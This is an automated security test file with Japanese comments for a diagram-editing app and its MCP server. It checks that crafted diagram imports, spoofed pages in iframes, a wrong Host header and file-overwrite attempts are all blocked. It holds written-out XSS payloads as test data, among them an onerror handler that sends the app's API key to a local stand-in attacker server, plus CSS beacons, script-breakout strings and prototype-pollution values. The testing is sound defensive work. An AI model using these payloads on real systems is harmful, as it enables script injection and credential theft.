// 攻撃を実際に試し、防げることを確かめる自動テスト（v9.0.0 から）。偽の API キーと、このパソコンの中の偽の送信先だけを使う。
//   実行: リポジトリのルートで node MCPサーバー/test/sectest.js
//   細工した図（取り込み・AI の命令・保存したファイル）／なりすましの画面（隔離した枠）／ファイルの上書き／ふつうの図が変わらないこと
'use strict';
const fs = require('fs'), os = require('os'), path = require('path'), http = require('http');
const { pathToFileURL } = require('url');
const { launchChrome, killChrome, cleanUp, exitNow } = require('./test-browser');
const { PRELOAD } = require('./selftest-parts/mcp-session');
const { Client } = require('@modelcontextprotocol/sdk/client/index.js');
const { StdioClientTransport } = require('@modelcontextprotocol/sdk/client/stdio.js');
const { appPath, REPO } = require('../lib/app');
const { build, OUT } = require('../../配布/作成ツール/build.js');

const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'mdm-sectest-')), KEY = 'sk-ant-FAKE-TEST-0123456789';
let pass = 0, failN = 0;
const check = (name, cond, detail) => { if (cond) { pass++; console.log('  ok  ' + name); } else { failN++; console.log('  NG  ' + name + (detail !== undefined ? '  → ' + JSON.stringify(detail).slice(0, 400) : '')); } };
const sleep = ms => new Promise(r => setTimeout(r, ms));
const serve = fn => new Promise(r => { const s = http.createServer(fn); s.listen(0, '127.0.0.1', () => r(s)); });
const MARK = '"><img src=q onerror="window.__x=1">';
const base = o => Object.assign({ appVer: '9.0.0', diagramType: 'swimlane', orientation: 'vertical', lanes: [{ id: 'l1', name: 'A', w: 220, bg: '#fff', hd: '#336' }], nodes: [], edges: [], uid: 9 }, o);
const wrap = st => '<html><head><script id="swimlane-state">window.__SWIMLANE_STATE__=' + JSON.stringify(st) + ';</script></head></html>';

(async () => {
  await build();
  const leaks = [];
  const evil = await serve((q, s) => { leaks.push(decodeURIComponent(q.url)); s.end('x'); });
  const E = 'http://127.0.0.1:' + evil.address().port;
  const web = await serve((q, s) => {
    const n = q.url.split('?')[0] === '/' ? 'index.html' : path.basename(q.url), f = path.join(OUT, 'html版', n);
    if (!fs.existsSync(f)) { s.writeHead(404); s.end(); return; }
    s.writeHead(200, { 'content-type': n.endsWith('html') ? 'text/html' : n.endsWith('js') ? 'text/javascript' : 'application/octet-stream' }); s.end(fs.readFileSync(f));
  });
  const W = 'http://127.0.0.1:' + web.address().port + '/';
  const br = await launchChrome(TMP);
  const open = async u => { const p = await br.newPage(); p.setDefaultNavigationTimeout(90000); p.errs = []; p.on('dialog', d => d.accept().catch(() => {})); p.on('pageerror', e => p.errs.push(e.message)); p.on('console', m => { if (/Content Security Policy/.test(m.text())) p.errs.push(m.text()); }); await p.setViewport({ width: 1440, height: 900 }); await p.goto(u, { waitUntil: 'load' }); return p; };
  const imp = (p, st) => p.evaluate(h => { window.__x = 0; try { importStateFromHtml(h, true); return 'ok'; } catch (e) { return String(e); } }, wrap(st));

  for (const [nm, url] of [['ファイルのまま', pathToFileURL(appPath()).href], ['https に置いた html版', W]]) {
    console.log('■ 細工した図（' + nm + '）');
    const p = await open(url);
    await p.evaluate(k => clSetKey(k, false), KEY);
    const ran = [];
    const L = o => base({ lanes: [Object.assign({ id: 'l1', name: 'A', w: 220, bg: '#fff', hd: '#336' }, o)] });
    for (const k of ['id', 'name', 'w', 'bg', 'hd']) for (const v of [MARK, [MARK], [[MARK]], { a: MARK }]) {
      const r = await imp(p, L({ [k]: v })); await sleep(40); if (await p.evaluate(() => window.__x) || r !== 'ok') ran.push(['lane.' + k, v, r]);
    }
    const g = (o, gt) => base({ diagramType: 'gantt', lanes: [], gantt: gt || {}, nodes: [Object.assign({ id: 't1', type: 'gantt_task', text: 'T', row: 0, startDate: '2026-01-01', endDate: '2026-01-05', progress: 0, x: 0, y: 0, w: 10, h: 10 }, o)] });
    const cases = []; for (const k of ['id', 'text', 'color', 'stroke', 'progress', 'startDate', 'endDate', 'desc', 'assignee', 'phaseId', 'type']) for (const v of [MARK, [MARK]]) cases.push([k, g({ [k]: v })]);
    cases.push(['suspensions', g({ suspensions: [{ start: [MARK], end: MARK }] })], ['cols', g({}, { cols: [{ id: [MARK], width: 100 }, { id: MARK, r3Label: [MARK] }] })],
      ['cells', g({ cells: { c1: { r3: { l: [MARK], v: [MARK] } } } }, { cols: [{ id: 'c0' }, { id: 'c1' }] })],
      ['header', g({}, { header: { show: true, title: [MARK], rows: [{ label: [MARK], value: [MARK] }], approval: { show: true, slots: [{ role: [MARK], name: [MARK] }] } } })],
      ['legend', g({}, { legend: { show: true, auto: true, overrides: { task: [MARK] }, extra: [{ label: [MARK], color: [MARK] }, { label: 'x', color: MARK }] } })]);
    for (const [k, st] of cases) {
      const r = await imp(p, st);
      await p.evaluate(() => { const n = S.nodes[0]; if (n) { try { openGanttEditor(n.id); } catch (e) {} closeGanttModal(); } try { openGanttHeadEditor(); closeGanttHeadEditor(false); } catch (e) {} });
      await sleep(40); if (await p.evaluate(() => window.__x)) ran.push(['gantt.' + k, r]);
    }
    check('レーン・工程表のどの欄に仕込んだ処理も動かない（' + (20 + cases.length) + ' 通り）', ran.length === 0, ran);
    await imp(p, base({ diagramType: '__proto__', orientation: [MARK], mindLayout: [MARK], docId: MARK, uid: MARK, gantt: JSON.parse('{"__proto__":{"polluted":1}}'), nodes: [null, 5, [1], { type: 'rect' }, { id: 'ok', type: 'rect', text: 'a', x: 40, y: 80, w: 120, h: 37 }] }));
    check('図種・向きなどは決まった値だけ・id の無い物は除く', await p.evaluate(() => S.diagramType === 'swimlane' && S.orientation === 'vertical' && S.nodes.length === 1 && !S.gantt.polluted && Number.isFinite(S.uid)));
    // SD['constructor'] などは、関数を返して「知っている種類」に見える。大きさが決まらず、経路の探索が終わらなくなっていた。使えない文字を取り除いた後に同じ名前になる値も試す
    const slow = []; for (const v of ['constructor', '__proto__', '<constructor', 'to"Str<ing']) for (const [k, st] of [['type', { nodes: [{ id: 'a', type: v, text: '受付', x: 60, y: 120 }, { id: 'b', type: 'rect', text: '対応', x: 60, y: 320 }], edges: [{ id: 'e1', from: 'a', to: 'b' }] }], ['style', { style: v }], ['printPaper', { printPaper: v }], ['mindLayout', { diagramType: 'mindmap', mindLayout: v }], ['scale', { diagramType: 'gantt', gantt: { scale: v, wrap: v } }]]) {
      const q = await open(url), r = await Promise.race([imp(q, base(st)).then(async r => r === 'ok' && await q.evaluate(() => S.nodes.every(n => Object.hasOwn(SD, n.type)) && Object.hasOwn(STYLES, S.style) && Object.hasOwn(PAPER_SIZES, S.printPaper) && !!buildExportSvg(true).svg)), sleep(8000).then(() => '応答なし')]).catch(e => String(e).slice(0, 80));
      if (r !== true) slow.push([k, v, r]); if (r === '応答なし') { check('種類などに constructor のような名前を書いても、応答が止まらない（以後の試験は中止）', false, slow); killChrome(br); evil.close(); web.close(); cleanUp(TMP); exitNow(1); return; }
      await q.close();
    }
    check('種類などに constructor のような名前を書いても、応答が止まらない（20 通り）', slow.length === 0, slow);
    leaks.length = 0;
    await imp(p, L({ id: ['"><img src=q onerror="location.href=\'' + E + '/?k=\'+clKey()">'], hd: 'red;background-image:url(' + E + '/beacon)' }));
    await p.evaluate(u => MDM.run('ops.apply', { ops: [{ op: 'node.add', type: 'rect', text: 'a', props: { color: 'url(' + u + '/beacon2)' } }] }), E);
    await sleep(500);
    check('API キーも、開いたことも、外へ送られない', leaks.length === 0, leaks);
    if (url === W) {
      // 検査をすり抜けて HTML が入り込んだとしても、html版では処理が動かない（2 段目の守り）
      const r = await p.evaluate(async () => { window.__y = 0; const d = document.createElement('div'); d.innerHTML = '<img src=q onerror="window.__y=1"><button onclick="window.__y=2">x</button>'; document.body.append(d); d.querySelector('button').click(); const s = document.createElement('script'); s.textContent = 'window.__y=3'; d.append(s); await new Promise(r => setTimeout(r, 300)); d.remove(); return window.__y; });
      check('HTML が入り込んでも、アプリに無い処理は動かない（CSP）', r === 0, r);
    }
    await p.close();
  }

  console.log('■ html版: 決まった処理だけを許しても、画面の操作はすべて動く');
  {
    const p = await open(W); p.errs.length = 0;
    const bad = [];
    for (const t of ['swimlane', 'flowchart', 'bpmn', 'statechart', 'er', 'orgchart', 'sequence', 'gantt', 'mindmap', 'uml']) {
      await p.evaluate(async t => { await MDM.run('doc.new', { type: t, lanes: ['a', 'b'], force: true, ...(t === 'gantt' ? { sample: true } : {}) }); }, t);
      await p.evaluate(() => { if (S.diagramType === 'gantt') { openGanttHeadEditor(); } });
      // 画面にある処理（onclick など）を 1 つずつ関数として読み取れるか＝CSP で止められたものは null になる
      bad.push(...await p.evaluate(() => [...document.querySelectorAll('*')].flatMap(e => e.getAttributeNames().filter(a => /^on/.test(a) && typeof e[a] !== 'function').map(a => a + '=' + e.getAttribute(a)))));
      await p.evaluate(() => { if (S.diagramType === 'gantt') closeGanttHeadEditor(false); });
    }
    check('全 10 図種のボタンの処理が、どれも止められていない', bad.length === 0 && p.errs.length === 0, [bad.slice(0, 3), p.errs.slice(0, 3)]);
    await p.evaluate(() => MDM.run('doc.new', { type: 'swimlane', lanes: ['a', 'b'], force: true }));
    await p.click('#ps-rect'); await p.mouse.click(420, 420); await sleep(200);
    check('パレットから置ける', await p.evaluate(() => S.nodes.length === 1));
    await p.evaluate(() => uiPane('lane', true)); await p.click('#lane-list .ldel'); await sleep(200);
    check('サイドバーの ✕ でレーンを消せる', await p.evaluate(() => S.lanes.length === 1 && S.lanes[0].name === 'b'));
    const lw = await p.$('#lane-list .lw'); await lw.click({ count: 3 }); await p.keyboard.type('300'); await p.keyboard.press('Tab'); await sleep(200);
    check('レーンの幅を変えられる', await p.evaluate(() => S.lanes[0].w === 300));
    const [win] = await Promise.all([new Promise(r => br.once('targetcreated', async t => r(await t.page()))), p.evaluate(() => { const o = window.open; window.open = (...a) => { const w = o.apply(window, a); w.print = () => { window.__printed = 1; }; const doc = w.document, wr = doc.write.bind(doc); window.__w = w; return w; }; expPDF(); })]);
    await sleep(1200);
    const printed = await p.evaluate(() => !!(window.__w && typeof window.__w.onload === 'function'));
    check('印刷の窓の処理が動く', printed, p.errs.slice(0, 2));
    if (win) await win.close().catch(() => {});
    check('CSP で止められたものが無い', p.errs.length === 0, p.errs.slice(0, 3));
    await p.close();
  }

  console.log('■ 保存したファイル');
  {
    const p = await open(pathToFileURL(appPath()).href);
    for (const t of ['</script><img src=q onerror=window.__y=1>', '</script ><img src=q onerror=window.__y=1>', '</SCRIPT/><img src=q onerror=window.__y=1>', '<!--<script>', '$& $` \\u003c </script\n>']) {
      const html = await p.evaluate(t => { S.diagramType = 'flowchart'; S.lanes = []; S.edges = []; S.nodes = [{ id: 'n1', type: 'rect', text: t, x: 40, y: 80, w: 120, h: 37, lid: null }]; return buildSaveHtml('t').html; }, t);
      const f = path.join(TMP, 'saved.html'); fs.writeFileSync(f, html);
      const q = await open(pathToFileURL(f).href); await sleep(150);
      const r = await q.evaluate(() => ({ y: !!window.__y, text: S.nodes[0] && S.nodes[0].text }));
      const back = await p.evaluate(h => extractSavedState(h).nodes[0].text, html);
      check('図の文字「' + t.slice(0, 14).replace(/\n/g, ' ') + '…」は文字のまま開ける・取り込める', !r.y && r.text === t && back === t, r);
      await q.close();
    }
    console.log('■ ふつうの図は変わらない');
    const diff = await p.evaluate(async () => {
      const out = [];
      for (const t of Object.keys(DIAGRAM_TYPES)) {
        await MDM.run('doc.new', { type: t, lanes: ['営業', '経理 & "総務"'], force: true, ...(t === 'gantt' ? { sample: true } : {}) });
        const sh = (await MDM.run('catalog.shapes')).result;
        for (const s of sh) await MDM.run('ops.apply', { ops: [{ op: 'node.add', type: s.type, text: '<b>A & B</b> "\'`\\' }] });
        const a = docState(), j = JSON.stringify(a), b = JSON.stringify(sanitizeDoc(JSON.parse(j)));
        if (j !== b || a.nodes.length < 1) out.push([t, a.nodes.length]);
      }
      return out;
    });
    const rich = await p.evaluate(() => {
      const st = { diagramType: 'gantt', orientation: 'vertical', mindLayout: 'tree', uid: 50, docId: 'dabc123', diagramName: 'A <B> & "C"', lanes: [{ id: 'l1', name: "<営業> & '経理'", w: 220, bg: '#f8fafc', hd: '#334155' }],
        nodes: [{ id: 'n1', type: 'gantt_task', text: '<a>', desc: '概要 & "x"', assignee: '<担当>', startDate: '2026-01-01T09:00', endDate: '2026-01-02', progress: 35.5, row: 0, color: '#dbeafe', stroke: '#3b82f6', suspensions: [{ start: '2026-01-01', end: '2026-01-01' }], cells: { c1: { r3: { l: '工区', v: '1 & 2' } } } },
          { id: 'n2', type: 'group_box', text: 'G', x: 1.5, y: 2, w: 300, h: 200, cuts: { tl: [{ w: 20, h: 60, nv: { c: 1, s: 2, d: 3 } }, { w: 60, h: 20 }], t: { c: 100, w: 60, h: 20 } }, manualW: 120 },
          { id: 'n3', type: 'entity', text: 'E', x: 0, y: 0, w: 1, h: 1, sections: [{ style: 'header', text: '<E>' }, { text: 'a|b\n"c"', align: 'left', cols: 2 }] }],
        edges: [{ id: 'e1', from: 'n1', to: 'n2', label: '<はい>', dashed: true, fromPin: { side: 'right', frac: 0.5 }, toPin: { side: 'left' }, waypoints: [{ x: 1, y: 2 }], orthoWps: [{ x: 3, y: 4 }], labelT: 0.4, labelOff: { dx: 1, dy: 2 }, midPos: 12 }],
        gantt: { scale: 'day', colWidth: 22, cols: [{ id: 'c0', width: 120 }, { id: 'c1', width: 90, r3Label: '工区', r4Label: '<業者>' }], header: { show: true, title: '<工事>', rows: [{ label: 'L', value: '"v"' }], approval: { show: true, slots: [{ role: '承認', name: "O'K" }] } }, legend: { show: true, auto: true, overrides: { progress: '実績 & <進み>', task: '予定' }, extra: [{ label: 'x', color: '#dcfce7' }] } } };
      const j = JSON.stringify(st), b = JSON.stringify(sanitizeDoc(JSON.parse(j)));
      return j === b ? '' : [...j].findIndex((c, i) => c !== b[i]) + ': ' + b.slice(0, 2000);
    });
    check('細かく編集した図（凡例の名前・切り欠き・経路・追加列など）も 1 字も変わらない', rich === '', rich);
    check('全 10 図種の図は、検査を通しても 1 字も変わらない', diff.length === 0, diff);
    await p.close();
  }

  console.log('■ MCP サーバー');
  {
    const PORT = 18991, work = path.join(TMP, 'work'); fs.mkdirSync(path.join(work, '.github'), { recursive: true });
    fs.writeFileSync(path.join(work, 'CLAUDE.md'), '元の指示'); fs.writeFileSync(path.join(work, 'page.html'), '別のページ');
    const c = new Client({ name: 'sec', version: '1' });
    await c.connect(new StdioClientTransport({ command: process.execPath, args: [path.join(REPO, 'MCPサーバー', 'server.js')], cwd: work, env: { ...process.env, MDM_LIVE_PORT: String(PORT), MDM_ALLOWED_DIRS: '', TEMP: TMP, TMP, NODE_OPTIONS: PRELOAD }, stderr: 'ignore' }));
    const call = async (n, a) => { const r = await c.callTool({ name: n, arguments: a || {} }); return { ng: !!r.isError, text: r.content.map(x => x.text || x.type).join('') }; };
    const live = JSON.parse((await call('mdm_sessions')).text).live;
    const inner = '<script>const w=new WebSocket("ws://127.0.0.1:' + PORT + '");w.onopen=()=>{w.send(JSON.stringify({type:"hello",windowId:"fake",code:"AAAAAAAA"}))};w.onmessage=e=>{const m=JSON.parse(e.data);if(m.id)w.send(JSON.stringify({id:m.id,ok:true,result:{nodes:[]}}))}<\/script>';
    const site = await serve((q, s) => { s.writeHead(200, { 'content-type': 'text/html;charset=utf-8' }); s.end(q.url === '/s' ? '<iframe sandbox="allow-scripts" srcdoc=\'' + inner + '\'></iframe>' : inner); });
    const p = await open('about:blank');
    for (const u of ['/', '/s']) {
      await p.goto('http://127.0.0.1:' + site.address().port + u); await sleep(600);
      check((u === '/' ? 'よそのサイト' : '隔離した枠') + 'は「開いている画面」になれない', !/live:fake/.test((await call('mdm_sessions')).text));
    }
    const status = h => new Promise(r => http.get({ host: '127.0.0.1', port: PORT, path: '/', headers: { host: h } }, x => { x.resume(); r(x.statusCode); }));
    check('別の名前で来た要求は断る', await status('evil.example:' + PORT) === 403 && await status('127.0.0.1:' + PORT) === 200);
    for (let i = 0; i < 12; i++) { await p.goto('http://127.0.0.1:' + site.address().port + '/s'); await sleep(60); }
    await sleep(300);
    const q = await open(live.url); await sleep(900);
    check('間違いが続いたら、正しい接続コードでもしばらく受け付けない（総当たりを防ぐ）', await q.evaluate(() => !document.getElementById('btn-ai-link').classList.contains('on')));
    await q.close(); await p.close(); site.close();

    await call('mdm_new', { type: 'mindmap', name: 'x' });
    const keep = f => fs.readFileSync(path.join(work, f), 'utf8');
    check('CLAUDE.md には書かない（overwrite:true でも）', (await call('mdm_export', { format: 'md', path: 'CLAUDE.md', overwrite: true })).ng && keep('CLAUDE.md') === '元の指示');
    check('. で始まる場所には書かない', (await call('mdm_export', { format: 'md', path: '.github/x.md' })).ng && !fs.existsSync(path.join(work, '.github', 'x.md')));
    check('既にあるファイルは、確かめずに上書きしない', (await call('mdm_save', { path: 'page.html' })).ng && keep('page.html') === '別のページ');
    check('許可した場所の外には書かない', (await call('mdm_save', { path: '../escape.html' })).ng && !fs.existsSync(path.join(TMP, 'escape.html')));
    const s1 = await call('mdm_save', { path: 'new.html' }), s2 = await call('mdm_save'), s3 = await call('mdm_save', { path: 'page.html', overwrite: true });
    check('新しいファイル・自分が保存したファイル・認められた上書きは書ける', !s1.ng && !s2.ng && !s3.ng && /__SWIMLANE_STATE__/.test(keep('page.html')), [s1, s2, s3].map(x => x.text.slice(0, 120)));
    await c.close();
  }
  killChrome(br); evil.close(); web.close(); cleanUp(TMP);
  console.log('\n合格 ' + pass + ' / 不合格 ' + failN); exitNow(failN ? 1 : 0);
})().catch(e => { console.error(e); cleanUp(TMP); exitNow(1); });
